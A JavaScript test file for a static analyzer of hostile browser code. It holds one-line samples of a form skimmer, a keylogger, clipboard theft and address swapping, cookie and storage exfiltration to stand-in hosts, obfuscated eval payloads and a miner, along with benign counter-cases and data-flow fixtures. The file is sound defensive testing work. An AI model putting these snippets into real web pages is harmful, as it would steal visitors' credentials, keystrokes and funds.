import test from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { analyzeSync as analyze } from '../src/index.js';

const fixture = (name) => readFileSync(new URL(`./fixtures/encoded/${name}.js.txt`, import.meta.url), 'utf8');
const ids = (report) => report.findings.map((finding) => finding.id);

// Each row: a pattern seen in hostile scripts, the findings it must produce, and (optionally) text the
// deobfuscated layers must contain. Payload hosts are example.* names; nothing here is ever executed.
const HOSTILE = [
  ['aliased eval', 'const e = eval; e(payload);', ['dynamic-code-execution']],
  ['indirect eval', '(0, eval)(payload);', ['dynamic-code-execution']],
  ['computed global eval', 'window["ev" + "al"](payload);', ['dynamic-code-execution']],
  ['Function via constructor chain', '[].constructor.constructor(payload)();', ['dynamic-code-execution']],
  ['Function via unknown receiver', 'thing.constructor.constructor(payload)();', ['dynamic-code-execution']],
  ['timer with a string held in a variable', "const code = 'alert(1)'; setTimeout(code, 0);", ['dynamic-code-execution']],
  ['document.write of a script tag', 'document.write("<script src=//evil.example/x.js></script>");', ['dom-injection']],
  ['markup with an inline handler', "box.innerHTML = '<img src=x onerror=' + 'steal()>';", ['dom-injection']],
  ['remote dynamic import', 'import("https://evil.example/x.js");', ['remote-import']],
  ['blob worker', 'new Worker(URL.createObjectURL(new Blob([code])));', ['blob-code-execution']],
  ['socket handler declared elsewhere',
    'const ws = new WebSocket("wss://a.example"); function h(e) { eval(e.data); } ws.onmessage = h;',
    ['remote-code-execution-chain']],
  ['hex string array', 'var _0x1a2b = ["\\x65\\x76\\x61\\x6c"]; window[_0x1a2b[0]](x);', ['dynamic-code-execution']],
  ['character-code payload', 'eval(String.fromCharCode(97,108,101,114,116,40,49,41));', ['dynamic-code-execution'], 'alert(1)'],
  ['base64 payload', 'eval(atob("ZmV0Y2goJ2h0dHBzOi8vYy5leGFtcGxlL3gnKQ=="));', ['dynamic-code-execution', 'network-request'], "fetch('https://c.example/x')"],
  ['reversed string payload', 'new Function(")1(trela".split("").reverse().join(""))();', ['dynamic-code-execution'], 'alert(1)'],
  ['packer',
    "eval(function(p,a,c,k,e,d){e=function(c){return c};if(!''.replace(/^/,String)){while(c--){d[c]=k[c]||c}k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}('0(1.2)',3,3,'fetch|document|cookie'.split('|'),0,{}))",
    ['dynamic-code-execution', 'network-request', 'sensitive-browser-data'], 'fetch(document.cookie)'],
  ['form skimmer',
    'document.querySelectorAll("input").forEach(i => i.addEventListener("change", () => { new Image().src = "https://c.example/?d=" + btoa(i.value); }));',
    ['form-capture', 'data-exfiltration']],
  ['keylogger', 'document.addEventListener("keydown", e => navigator.sendBeacon("https://c.example", e.key));',
    ['keystroke-capture', 'data-exfiltration']],
  ['clipboard theft', 'navigator.clipboard.readText().then(t => fetch("https://c.example", { method: "POST", body: t }));',
    ['clipboard-access', 'data-exfiltration']],
  ['clipboard address swap',
    'document.addEventListener("copy", e => { e.clipboardData.setData("text/plain", "0x52908400098527886E0F7030069857D2E4169EE7"); e.preventDefault(); });',
    ['clipboard-hijack']],
  ['cookie in a redirect', 'location.href = "https://evil.example/" + document.cookie;', ['redirect', 'data-exfiltration']],
  ['cookie through a variable', 'var c = document.cookie; var q = encodeURIComponent(c); fetch("https://c.example/?" + q);', ['data-exfiltration']],
  ['storage over XHR', 'var x = new XMLHttpRequest(); x.open("POST", "https://c.example"); x.send(localStorage.getItem("token"));', ['data-exfiltration']],
  ['debugger trap', 'setInterval(function () { debugger; }, 100);', ['anti-debugging']],
  ['devtools probe', 'if (window.outerWidth - window.innerWidth > 160) { document.body.innerHTML = ""; }', ['anti-debugging']],
  ['wallet drain', 'ethereum.request({ method: "eth_sendTransaction", params: [tx] });', ['wallet-interaction']],
  ['miner', 'var m = new CoinHive.Anonymous("site-key"); m.start();', ['crypto-mining']],
  ['fingerprinting',
    'var fp = [navigator.userAgent, navigator.hardwareConcurrency, navigator.deviceMemory, screen.width, canvas.toDataURL()].join("|");',
    ['fingerprinting']],
  ['html document with inline script', '<html><body><script>eval(atob("YWxlcnQoMSk="))</script></body></html>', ['dynamic-code-execution'], 'alert(1)'],
  ['html event handler', '<img src="x" onerror="eval(name)">', ['dynamic-code-execution']],
  ['javascript: URL', 'javascript:eval(name)', ['dynamic-code-execution']],
];

for (const [name, source, expected, layerText] of HOSTILE) {
  test(`hostile: ${name}`, () => {
    const report = analyze(source);
    for (const id of expected) assert.ok(ids(report).includes(id), `expected ${id}, got ${ids(report).join(', ') || 'nothing'}`);
    assert.notEqual(report.risk, 'none');
    if (layerText) {
      assert.ok(report.deobfuscated.layers.some((layer) => layer.code.includes(layerText)),
        `expected a decoded layer containing ${layerText}`);
    }
    assert.doesNotThrow(() => JSON.stringify(report));
  });
}

const OBFUSCATOR = ['obfuscator-default', 'obfuscator-norotate', 'obfuscator-base64', 'obfuscator-rc4'];
for (const name of OBFUSCATOR) {
  test(`encoder output: ${name} is read through its string array`, () => {
    const report = analyze(fixture(name));
    for (const id of ['dynamic-code-execution', 'network-request', 'sensitive-browser-data', 'data-exfiltration']) {
      assert.ok(ids(report).includes(id), `expected ${id}, got ${ids(report).join(', ')}`);
    }
    assert.ok(report.indicators.urls.includes('https://collect.example.net/log'));
    assert.match(report.deobfuscated.code, /document\.cookie/);
    assert.match(report.deobfuscated.code, /collect\.example\.net/);
    assert.doesNotMatch(report.deobfuscated.code, /parseInt/);
  });
}

// The accessor replaces itself on first call, and the rotation loop shares a statement with the payload.
test('encoder output: a self-redefining accessor is read, and the payload beside the rotation loop is kept', () => {
  const report = analyze(fixture('obfuscator-selfdefining'));
  const { code } = report.deobfuscated;
  assert.match(code, /createElement\("script"\)/);
  assert.match(code, /\.appendChild\(/);
  assert.match(code, /document\.referrer/);
  assert.match(code, /\.src\s*=\s*"https:\/\/cdn\.collect\.example\.net\/event\.min\."\s*\+/);
  assert.doesNotMatch(code, /parseInt|_0x58f1|_0xc4a7/);
  assert.ok(report.indicators.domains.includes('cdn.collect.example.net'), JSON.stringify(report.indicators));
  // Everything in the file is read; only the script it loads, from an address built with the time, is not.
  assert.deepEqual(report.verdict.reasons, ['At least one DOM script destination could not be resolved statically.']);
});

test('encoder output: JSFuck expression is decoded to the code it builds', () => {
  const report = analyze(fixture('jsfuck-expression'));
  assert.match(report.deobfuscated.code, /"alert\(1\)"\)\s*;?$/);
});

test('encoder output: JSFuck program is a Function-constructor sink with its payload as a layer', () => {
  const report = analyze(fixture('jsfuck-eval'));
  assert.ok(ids(report).includes('dynamic-code-execution'));
  assert.ok(ids(report).includes('network-request'));
  assert.ok(report.deobfuscated.layers.some((layer) => layer.code.includes("fetch('https://collect.example.net/x')")));
});

// Ordinary code. None of it may raise a high or critical finding, an exfiltration or a low-confidence verdict.
const BENIGN = [
  ['debounce', 'function debounce(fn, ms) { let t; return (...a) => { clearTimeout(t); t = setTimeout(() => fn(...a), ms); }; }'],
  ['timer with a callback variable', 'setTimeout(callback, 0); setInterval(tick, 1000);'],
  ['templating', 'list.innerHTML = items.map((item) => `<li>${escapeHtml(item.name)}</li>`).join("");'],
  ['form validation', 'form.addEventListener("submit", (e) => { if (!email.value.includes("@")) { e.preventDefault(); error.textContent = "Invalid"; } });'],
  ['keyboard shortcut', 'document.addEventListener("keydown", (e) => { if (e.key === "Escape") closeModal(); });'],
  ['local import', 'const mod = await import("./chunk-settings.js");', 'medium'],
  ['class with constructor', 'class A { constructor() { this.constructor.name; } }'],
  ['image swap', 'img.src = remote; thumb.src = "/static/a.png";'],
  ['copy button', 'button.addEventListener("click", () => navigator.clipboard.writeText(link.href));'],
  ['minified library shape', 'var a=function(b,c){return b+c},d=[1,2,3].map(function(e){return e*2});console.log(a(d[0],d[1]));'],
  ['feature detection', 'if (window.innerWidth < 600) document.body.classList.add("narrow");'],
  ['static redirect', 'location.href = "/login";'],
];

for (const [name, source, confidence = 'high'] of BENIGN) {
  test(`benign: ${name}`, () => {
    const report = analyze(source);
    const loud = report.findings.filter((finding) => ['high', 'critical'].includes(finding.severity));
    assert.deepEqual(loud.map((finding) => finding.id), []);
    assert.ok(!ids(report).includes('data-exfiltration'));
    assert.equal(report.verdict.confidence, confidence);
  });
}

// These paired fixtures are parsed only. They use a reserved host and synthetic input labels.
const reportURL = 'https://example.test/report';
const fixtureValue = "sessionStorage.getItem('fixture')";
const postFixture = (body, destination = JSON.stringify(reportURL)) =>
  `fetch(${destination}, { method: 'POST', body: ${body} });`;
const flowRules = ['data-exfiltration', 'form-capture', 'keystroke-capture'];

function expectFlow(source, kind, related = []) {
  const report = analyze(source);
  assert.ok(ids(report).includes('network-request'), source);
  const flows = report.findings.filter(({ id }) => flowRules.includes(id));
  const expected = kind ? ['data-exfiltration', ...related] : [];
  assert.deepEqual(flows.map(({ id }) => id).sort(), expected.sort(), source);
  const exfiltration = flows.find(({ id }) => id === 'data-exfiltration');
  if (kind) assert.deepEqual(exfiltration.evidence.occurrences.map(({ detail }) => detail), [
    `${kind} → ${reportURL} (fetch)`,
  ], source);
  return report;
}

test('flow pairs: a native URL provides the same destination as a literal URL', () => {
  expectFlow(postFixture(fixtureValue), 'browser storage');
  expectFlow(postFixture(fixtureValue, `new URL(${JSON.stringify(reportURL)})`), 'browser storage');
  const setup = `const target = new URL('/report', 'https://example.test'); const alias = target;`;
  expectFlow(setup + postFixture(fixtureValue, 'alias'), 'browser storage');
  expectFlow(setup + postFixture(fixtureValue, 'alias.href'), 'browser storage');
  expectFlow(setup + `alias.pathname = '/local';` + postFixture(fixtureValue, 'target'));
  expectFlow(postFixture(fixtureValue, "new URL('/report', import.meta.url)"));

  expectFlow(`class URL { constructor(value) { this.value = value; } } ` +
    postFixture(fixtureValue, `new URL(${JSON.stringify(reportURL)})`));
});

test('flow pairs: a native Request supplies its destination and effective body', () => {
  const request = `new Request(${JSON.stringify(reportURL)}, { method: 'POST', body: ${fixtureValue} })`;
  expectFlow(`fetch(${request});`, 'browser storage');
  expectFlow(`const request = ${request}; const alias = request; fetch(alias);`, 'browser storage');
  expectFlow(`const request = ${request}; fetch(request, { body: 'ready' });`);
  expectFlow(`const request = ${request}; fetch(request, { headers: { Accept: 'text/plain' } });`, 'browser storage');
  expectFlow(`const request = ${request}; fetch(request, { body: null });`, 'browser storage');
  expectFlow(`const request = ${request}; fetch(request, { body: '' });`);
  expectFlow(`const request = ${request}; fetch(request, { body: 'ready', ...runtimeOptions });`, 'browser storage');
  expectFlow(`const request = ${request}; fetch(request, { body: 'ready', [runtimeKey]: null });`, 'browser storage');
  expectFlow(`const request = ${request}; fetch(request, { ...runtimeOptions, body: 'ready' });`);
  expectFlow(`const { Request: NativeRequest } = window; fetch(${request.replace('new Request', 'new NativeRequest')});`, 'browser storage');
  expectFlow(`class Request { constructor(url, options) { this.url = url; this.options = options; } } fetch(${request});`);
});

test('fetch state pairs: GET and HEAD carry only URL data when a request is possible', () => {
  const url = JSON.stringify(reportURL);
  const query = `${url} + '?label=' + document.cookie`;
  expectFlow(postFixture(fixtureValue), 'browser storage');
  expectFlow(`fetch(${query}, {method: 'GET'});`, 'cookies');
  expectFlow(`fetch(${query}, {method: 'GET', body: ${fixtureValue}});`, 'cookies');
  expectFlow(`fetch(${query}, {method: 'GET', body: ''});`);
  expectFlow(`fetch(${query}, {body: 'ready'});`);
  expectFlow(`fetch(${url}, {body: ${fixtureValue}});`);
  expectFlow(`const address = new URL(${url}); fetch(address, {body: ${fixtureValue}});`);
  expectFlow(`const address = new URL(${url}); fetch(address, {method: 'POST', body: ${fixtureValue}});`, 'browser storage');
  expectFlow(`fetch.call(window, ${query}, {method: 'hEaD', body: null});`, 'cookies');
  expectFlow(`fetch.call(window, ${query}, {method: 'hEaD', body: 'ready'});`);
  expectFlow(`fetch(${url}, {method: runtimeMethod, body: ${fixtureValue}});`, 'browser storage');
  expectFlow(`fetch(${url}, {method: 'POST', body: document.cookie ? 'ready' : 'pending'});`, 'cookies');
  expectFlow(`fetch(${url}, {method: 'HEAD', body: document.cookie ? 'ready' : 'pending'});`);
  expectFlow(`const method = flag ? 'GET' : 'HEAD'; fetch(${url}, {method, body: ${fixtureValue}});`);
  expectFlow(`const method = flag ? 'GET' : 'POST'; fetch(${url}, {method, body: ${fixtureValue}});`, 'browser storage');
  expectFlow(`fetch(${url}, {...runtimeOptions, body: ${fixtureValue}});`, 'browser storage');
  expectFlow(`fetch(${url}, {...runtimeOptions, method: 'GET', body: ${fixtureValue}});`);
});

test('fetch state pairs: nested Requests validate their own method and body before the outer fetch', () => {
  const url = JSON.stringify(reportURL);
  const body = '`label=${' + fixtureValue + '}`';
  const request = (method) => `new Request(${url}, {method: '${method}', body: ${body}})`;
  expectFlow(`fetch(new Request(${request('POST')}));`, 'browser storage');
  expectFlow(`fetch(new Request(${request('GET')}, {method: 'POST'}));`);
  expectFlow(`fetch(new Request(${request('POST')}, {method: 'HEAD'}));`);
  expectFlow(`fetch(${request('POST')}, {method: 'GET', body: null});`);

  const bodyless = `new Request(${url} + '?label=' + document.cookie, {method: 'HEAD'})`;
  expectFlow(`fetch(${bodyless});`, 'cookies');
  expectFlow(`fetch(${bodyless}, {body: 'ready'});`);
  expectFlow(`fetch(${bodyless}, {method: 'POST', body: ${body}});`, 'browser storage, cookies');
});

test('fetch state pairs: a definitely present override replaces the inherited Request body', () => {
  const request = `const request = new Request(${JSON.stringify(reportURL)}, {method: 'POST', body: ${fixtureValue}});`;
  const forwarded = `const forward = fetch.bind(window, request);`;
  expectFlow(request + forwarded + 'forward({body: null});', 'browser storage');
  expectFlow(request + forwarded + 'forward({body: undefined});', 'browser storage');
  expectFlow(request + forwarded + 'forward({body: void document.cookie});', 'browser storage');
  expectFlow(request + forwarded + 'forward({body: (document.cookie, null)});', 'browser storage');
  expectFlow(request + forwarded + 'forward({body: `fixed-${runtimeLabel}`});');
  expectFlow(request + forwarded + 'forward({body: `label=${document.cookie}`});', 'cookies');
  expectFlow(request + forwarded + "forward({body: new Blob(['ready'])});");
  expectFlow(request + forwarded + 'forward({body: runtimeBody});', 'browser storage');
  expectFlow(request + forwarded + 'forward(...runtimeOptions);', 'browser storage');
  expectFlow(request + 'fetch(new Request(request, {body: null}));', 'browser storage');
  expectFlow(request + "fetch(new Request(request, {body: 'fixed-' + runtimeLabel}));");
});

test('fetch state pairs: literal Request argument spreads preserve destination and body positions', () => {
  const url = JSON.stringify(reportURL);
  const init = `{method: 'POST', body: ${fixtureValue}}`;
  expectFlow(`fetch(new Request(${url}, ${init}));`, 'browser storage');
  expectFlow(`fetch(new Request(...[...[ ${url}, ${init} ]]));`, 'browser storage');
  expectFlow(`fetch(new Request(...[${url}, , ${init}]));`);
  expectFlow(`fetch(new Request(${url}, ...runtimeOptions));`);
  expectFlow(`fetch(new Request(...[${url} + '?label=' + document.cookie]));`, 'cookies');
  expectFlow(`class Request {} fetch(new Request(...[${url}, ${init}]));`);
});

test('fetch state pairs: bound fetch options are read at invocation while Request snapshots its input', () => {
  const url = JSON.stringify(reportURL);
  const setup = `const init = {method: 'POST', body: ${fixtureValue}}; const alias = init;`;
  expectFlow(setup + `const forward = fetch.bind(window, ${url}, init); forward();`, 'browser storage');
  expectFlow(setup + `const forward = fetch.bind(window, ${url}, init); alias.body = 'ready'; forward();`);
  expectFlow(setup + `const request = new Request(${url}, init); alias.body = 'ready'; fetch(request);`, 'browser storage');
  expectFlow(setup + `alias.body = 'ready'; const request = new Request(${url}, init); fetch(request);`);
  expectFlow(setup + `const forward = fetch.bind(window, ${url}, init); alias.method = 'GET'; forward();`);
  expectFlow(setup + `const request = new Request(${url}, init); alias.method = 'GET'; fetch(request);`, 'browser storage');
  expectFlow(setup + `delete alias.body; fetch(${url}, init);`);
  expectFlow(setup + `if (flag) delete alias.body; fetch(${url}, init);`, 'browser storage');
  expectFlow(setup + `fetch(${url}, init, alias.body = 'ready');`);
  expectFlow(setup + `fetch(${url}, (alias.body = 'ready', init));`);
  expectFlow(setup + `const copied = {...init}; alias.body = 'ready'; fetch(${url}, copied);`, 'browser storage');
  expectFlow(setup + `alias.body = 'ready'; const copied = {...init}; fetch(${url}, copied);`);
  expectFlow(setup + `Object.freeze(init); alias.body = 'ready'; fetch(${url}, init);`, 'browser storage');
  expectFlow(`const init = {method: 'POST', body: 'ready'};
    ({value: init.body} = {value: ${fixtureValue}}); fetch(${url}, init);`, 'browser storage');
  expectFlow(`const init = {method: 'POST', body: 'ready'};
    ({value: init.body} = {value: 'ready'}); fetch(${url}, init);`);
  expectFlow(`const init = {body: ${fixtureValue}};
    [init.method] = ['POST']; fetch(${url}, init);`, 'browser storage');
});

test('flow pairs: native URL objects resolve destinations across browser transports', () => {
  const socketURL = 'wss://example.test/report';
  const pairs = [
    ['sendBeacon', reportURL, (target) => `navigator.sendBeacon(${target}, ${fixtureValue});`],
    ['XMLHttpRequest', reportURL, (target) => `const xhr = new XMLHttpRequest(); xhr.open('POST', ${target}); xhr.send(${fixtureValue});`],
    ['WebSocket', socketURL, (target) => `const connection = new WebSocket(${target}); connection.send(${fixtureValue});`],
  ];
  for (const [via, url, source] of pairs) {
    for (const target of [JSON.stringify(url), `new URL(${JSON.stringify(url)})`]) {
      const finding = analyze(source(target)).findings.find(({ id }) => id === 'data-exfiltration');
      assert.deepEqual(finding?.evidence.occurrences.map(({ detail }) => detail), [`browser storage → ${url} (${via})`]);
    }
  }
});

test('flow pairs: fetch follows the effective body through stable records and spreads', () => {
  const destination = JSON.stringify(reportURL);
  const headers = `{ Authorization: ${fixtureValue} }`;
  expectFlow(`fetch(${destination}, { method: 'POST', headers: ${headers} });`);
  expectFlow(`const options = { method: 'POST', headers: ${headers} }; fetch(${destination}, options);`);
  expectFlow(`const options = { method: 'POST', ['hea' + 'ders']: ${headers} }; fetch(${destination}, { ...options });`);
  expectFlow(`const options = { method: 'POST', body: 'ready' }; fetch(${destination}, { ...options, body: ${fixtureValue} });`, 'browser storage');
  expectFlow(`const options = { method: 'POST', body: ${fixtureValue} }; fetch(${destination}, { ...options, body: 'ready' });`);
  expectFlow(`fetch(${destination}, { method: 'POST', body: ${fixtureValue}, body: 'ready' });`);
  expectFlow(`const known = { headers: ${headers} }; const options = { ...known, ...runtimeOptions, body: 'ready' };
    fetch(${destination}, options);`);
});

test('flow pairs: selecting a stable own property excludes neighboring properties', () => {
  const setup = `const payload = { status: 'ready', preview: ${fixtureValue} };`;
  expectFlow(setup + postFixture('JSON.stringify(payload)'), 'browser storage');
  expectFlow(setup + postFixture("payload['pre' + 'view']"), 'browser storage');
  expectFlow(setup + postFixture('payload.status'));
  expectFlow(`const record = { ['val' + 'ue']: 'ready' };` + postFixture('record.value'));
  expectFlow(`const local = { target: { value: 'ready' } }; const { target: { value } } = local;` + postFixture('value'));
  expectFlow(`const local = { querySelector() { return { value: 'ready' }; } }; const { value } = local.querySelector();` +
    postFixture('value'));
  expectFlow(`const payload = { preview: { value: 'ready' } }; payload.preview.value = ${fixtureValue};` +
    postFixture('payload.preview'), 'browser storage');
});

test('flow pairs: clipboard promises and DOM collections use stable callback bindings', () => {
  const receiveText = postFixture('text');
  const inline = expectFlow(`navigator.clipboard.readText().then(text => { ${receiveText} });`, 'clipboard text');
  const named = expectFlow(`function onRead(text) { ${receiveText} } const alias = onRead; navigator.clipboard.readText().then(alias);`, 'clipboard text');
  assert.ok(ids(inline).includes('clipboard-access'));
  assert.ok(ids(named).includes('clipboard-access'));
  expectFlow(`function onRead(text) { ${receiveText} } Promise.resolve('ready').then(onRead);`);
  expectFlow(`let handler = () => {}; navigator.clipboard.readText().then(handler);
    handler = text => { ${receiveText} };`);
  expectFlow(`function onRead(text) { ${receiveText} }
    const result = navigator.clipboard.readText(); const alias = result;
    alias.then = callback => callback('ready'); result.then(onRead);`);

  const receiveField = postFixture('value');
  expectFlow(`document.querySelectorAll('input').forEach(({value}) => { ${receiveField} });`, 'form values', ['form-capture']);
  expectFlow(`function onField({value}) { ${receiveField} } document.querySelectorAll('input').forEach(onField);`, 'form values', ['form-capture']);
  expectFlow(`function onField({value}) { ${receiveField} } Array.from(document.querySelectorAll('input')).map(onField);`, 'form values', ['form-capture']);
  expectFlow(`function onField({value}) { ${receiveField} } [{value: 'ready'}].forEach(onField);`);
  expectFlow(`const local = { from() { return [{value: 'ready'}]; } };
    local.from(document.querySelectorAll('input')).map(({value}) => { ${receiveField} });`);
  expectFlow(`function onField({value}) { ${receiveField} }
    const nodes = document.querySelectorAll('input'); const alias = nodes;
    alias.forEach = callback => callback({value: 'ready'}); nodes.forEach(onField);`);
});

test('flow pairs: native keyboard event receivers are distinct from local emitters', () => {
  const handler = `event => { ${postFixture('event.key')} }`;
  expectFlow(`document.addEventListener('keydown', ${handler});`, 'keystrokes', ['keystroke-capture']);
  expectFlow(`const alias = window; alias.onkeydown = ${handler};`, 'keystrokes', ['keystroke-capture']);
  expectFlow(`const inputs = document.querySelectorAll('input'); inputs.item(0).addEventListener('keydown', ${handler});`, 'keystrokes', ['keystroke-capture']);
  expectFlow(`document.body.firstElementChild.addEventListener('keydown', ${handler});`, 'keystrokes', ['keystroke-capture']);
  expectFlow(`const emitter = { addEventListener(type, handler) { handler({key: 'action'}); } }; emitter.addEventListener('keydown', ${handler});`);
  expectFlow(`const emitter = {}; emitter.onkeydown = ${handler};`);
  expectFlow(`const scope = document; scope.addEventListener = (type, callback) => callback({key: 'action'});
    document.addEventListener('keydown', ${handler});`);
  expectFlow(`const local = { addEventListener(type, handler) { handler({target: {value: 'ready'}}); } };
    local.addEventListener('change', ({target: {value}}) => { ${postFixture('value')} });`);
});

function expectNativeTransport(source, via, options = {}) {
  const { network = 1, destinations = [reportURL] } = options;
  const { findings } = analyze(source);
  const requests = findings.find(({ id }) => id === 'network-request')?.evidence.occurrences ?? [];
  const flows = findings.find(({ id }) => id === 'data-exfiltration')?.evidence.occurrences ?? [];
  assert.equal(requests.length, network, source);
  assert.deepEqual(flows.map(({ detail }) => detail),
    destinations.map((destination) => `browser storage → ${destination} (${via})`), source);
}

test('argument array pairs: stable aliases keep fetch and Beacon arguments in their original slots', () => {
  const url = JSON.stringify(reportURL);
  const init = `{method: 'POST', body: ${fixtureValue}}`;
  const fetchArgs = `const values = [${url}, ${init}]; const alias = values;`;
  for (const call of [
    'fetch(...alias);',
    'fetch.call(window, ...alias);',
    'fetch.apply(window, alias);',
    'fetch(...[...alias]);',
    'const send = fetch.bind(window, ...alias); send();',
    'const send = fetch.bind(window); send(...alias);',
    '((params) => fetch(...params))(alias);',
    '((params) => fetch.apply(window, params))(alias);',
  ]) expectNativeTransport(fetchArgs + call, 'fetch');
  expectNativeTransport(fetchArgs + 'const fetch = () => {}; fetch(...alias);', 'fetch',
    { network: 0, destinations: [] });

  const beaconArgs = `const values = [${url}, ${fixtureValue}]; const alias = values;`;
  for (const call of [
    'navigator.sendBeacon(...alias);',
    'navigator.sendBeacon.apply(navigator, alias);',
    'const send = navigator.sendBeacon.bind(navigator, ...alias); send();',
    '((args) => navigator.sendBeacon(...args))(alias);',
  ]) expectNativeTransport(beaconArgs + call, 'sendBeacon');
  expectNativeTransport(beaconArgs + 'navigator.sendBeacon.apply({}, alias);', 'sendBeacon',
    { network: 0, destinations: [] });
});

test('argument array pairs: mutation and escape invalidate arguments projected from the array', () => {
  const url = JSON.stringify(reportURL);
  const init = `{method: 'POST', body: ${fixtureValue}}`;
  const makeFetch = (before) => `((args) => { ${before} fetch.apply(window, args); })([${url}, ${init}]);`;
  expectNativeTransport(makeFetch(''), 'fetch');
  for (const mutation of [
    'args.pop();',
    "args.splice(1, 1, {method: 'POST', body: 'ready'});",
    'const alias = args; alias.shift();',
    'args.length = 1;',
    'inspect(args);',
  ]) expectNativeTransport(makeFetch(mutation), 'fetch', { destinations: [] });

  const makeBeacon = (before) => `const args = [${url}, ${fixtureValue}]; ${before}
    navigator.sendBeacon.apply(navigator, args);`;
  expectNativeTransport(makeBeacon(''), 'sendBeacon');
  expectNativeTransport(makeBeacon('const alias = args; alias.pop();'), 'sendBeacon', { destinations: [] });
  expectNativeTransport(makeBeacon("args[1] = 'ready';"), 'sendBeacon', { destinations: [] });

  const constructor = (before) => `const args = [${url}, ${init}]; ${before}
    fetch(new Request(...args));`;
  expectNativeTransport(constructor(''), 'fetch');
  expectNativeTransport(constructor('args.pop();'), 'fetch', { destinations: [] });
  const setup = `const args = [${url}, ${init}];`;
  expectNativeTransport(setup + 'let alias = args; if (flag) alias = other; alias.pop(); fetch(...args);', 'fetch',
    { destinations: [] });
  expectNativeTransport(setup + 'let alias = args; alias = []; alias.pop(); fetch(...args);', 'fetch');
  expectNativeTransport(setup + 'let alias; inspect(alias = args); fetch(...args);', 'fetch',
    { destinations: [] });
  expectNativeTransport(`((args) => { fetch.apply(window, args); args.pop(); })([${url}, ${init}]);`, 'fetch');
});

test('argument array pairs: sparse slots and opaque spreads preserve positional uncertainty', () => {
  const url = JSON.stringify(reportURL);
  const init = `{method: 'POST', body: ${fixtureValue}}`;
  const sparse = `const args = [${url}, , ${init}];`;
  for (const call of ['fetch(...args);', 'fetch.apply(window, args);', 'fetch(new Request(...args));']) {
    expectNativeTransport(sparse + call, 'fetch', { destinations: [] });
  }
  expectNativeTransport(`const args = [${url}, , ${fixtureValue}]; navigator.sendBeacon(...args);`, 'sendBeacon',
    { destinations: [] });

  const query = `${url} + '?label=' + ${fixtureValue}`;
  expectNativeTransport(`const args = [${query}, ...runtimeArgs]; fetch(...args);`, 'fetch');
  expectNativeTransport(`const args = [...runtimeArgs, ${query}, ${init}]; fetch(...args);`, 'fetch',
    { destinations: [] });
  expectNativeTransport(`const prefix = [${url}]; const args = [...prefix, ${init}];
    fetch(new Request(...args));`, 'fetch');
  const replacedIterator = `const args = [${url}, ${init}];
    Array.prototype[Symbol.iterator] = function* () { yield ${url}; };`;
  expectNativeTransport(replacedIterator + 'fetch(...args);', 'fetch', { destinations: [] });
  expectNativeTransport(replacedIterator + 'fetch.apply(window, args);', 'fetch');
});

test('argument array pairs: bind captures slots and Request captures options at construction', () => {
  const url = JSON.stringify(reportURL);
  const sensitive = `{method: 'POST', body: ${fixtureValue}}`;
  const clean = "{method: 'POST', body: 'ready'}";
  const setup = (options) => `const init = ${options}; const args = [${url}, init];`;
  const bind = 'const send = fetch.bind(window, ...args);';
  expectNativeTransport(setup(sensitive) + bind + `args[1] = ${clean}; send();`, 'fetch');
  expectNativeTransport(setup(clean) + bind + `args[1] = ${sensitive}; send();`, 'fetch',
    { destinations: [] });
  expectNativeTransport(setup(sensitive) + bind + "init.body = 'ready'; send();", 'fetch',
    { destinations: [] });
  expectNativeTransport(setup(sensitive) + bind + "init.method = 'HEAD'; send();", 'fetch',
    { destinations: [] });
  expectNativeTransport(setup(sensitive) + bind + "args[1].body = 'ready'; send();", 'fetch',
    { destinations: [] });
  expectNativeTransport(setup(sensitive) + bind + "const copy = [...args]; copy[1].body = 'ready'; send();", 'fetch',
    { destinations: [] });
  expectNativeTransport(setup(sensitive) + 'const send = fetch.bind(window, ...args, args.pop()); send();', 'fetch');
  expectNativeTransport(setup(sensitive) + 'fetch.apply(window, args, args.pop());', 'fetch',
    { destinations: [] });

  const request = 'const req = new Request(...args);';
  expectNativeTransport(setup(sensitive) + request + `args[1] = ${clean}; fetch(req);`, 'fetch');
  expectNativeTransport(setup(sensitive) + request + "init.body = 'ready'; fetch(req);", 'fetch');
  expectNativeTransport(setup(sensitive) + request + "args[1].body = 'ready'; fetch(req);", 'fetch');
  expectNativeTransport(setup(sensitive) + request + "init.method = 'HEAD'; fetch(req);", 'fetch');
  expectNativeTransport(setup(sensitive) + "init.method = 'HEAD';" + request + 'fetch(req);', 'fetch',
    { destinations: [] });
  expectNativeTransport(setup(sensitive) + 'class Request {} fetch(new Request(...args));', 'fetch',
    { destinations: [] });
});

test('native call pairs: fetch recognizes call, literal apply, invoked bind and literal spreads', () => {
  const url = JSON.stringify(reportURL);
  const init = `{method: 'POST', body: ${fixtureValue}}`;
  const args = `${url}, ${init}`;
  for (const source of [
    `fetch(${args});`,
    `window.fetch.call(window, ${args});`,
    `fetch.apply(window, [${args}]);`,
    `fetch.apply(window, [...[${args}]]);`,
    `const request = fetch.bind(window, ${url}); request(${init});`,
    `fetch.bind(window, ${url})(${init});`,
    `fetch(...[...[${args}]]);`,
    `const request = true ? window.fetch : (() => {}); request(${args});`,
    `const request = window.fetch || (() => {}); request(${args});`,
  ]) expectNativeTransport(source, 'fetch');
  for (const source of [
    `const fetch = () => {}; fetch.call(window, ${args});`,
    `const request = window.fetch; request.call = () => {}; request.call(window, ${args});`,
    `const request = window.fetch; request.apply = () => {}; request.apply(window, [${args}]);`,
    `const request = window.fetch; request.bind = () => () => {}; request.bind(window, ${url})(${init});`,
    `fetch.bind(window, ${args});`,
  ]) expectNativeTransport(source, 'fetch', { network: 0, destinations: [] });
  expectNativeTransport(`const request = window.fetch; request.call = () => {}; request(${args});`, 'fetch');
  expectNativeTransport(`fetch.apply(window, [${url}, , ${init}]);`, 'fetch', { destinations: [] });
  expectNativeTransport('fetch(...runtimeArgs);', 'fetch', { destinations: [] });
  expectNativeTransport('fetch.apply(window, runtimeArgs);', 'fetch', { destinations: [] });
  expectNativeTransport(`const request = fetch.bind(...runtimeArgs); request(${args});`, 'fetch', { destinations: [] });
});

test('native call pairs: Beacon wrappers require a matching navigator receiver and an invocation', () => {
  const url = JSON.stringify(reportURL);
  const args = `${url}, ${fixtureValue}`;
  for (const source of [
    `navigator.sendBeacon(${args});`,
    `navigator.sendBeacon.call(navigator, ${args});`,
    `const nav = navigator; nav.sendBeacon.apply(nav, [${args}]);`,
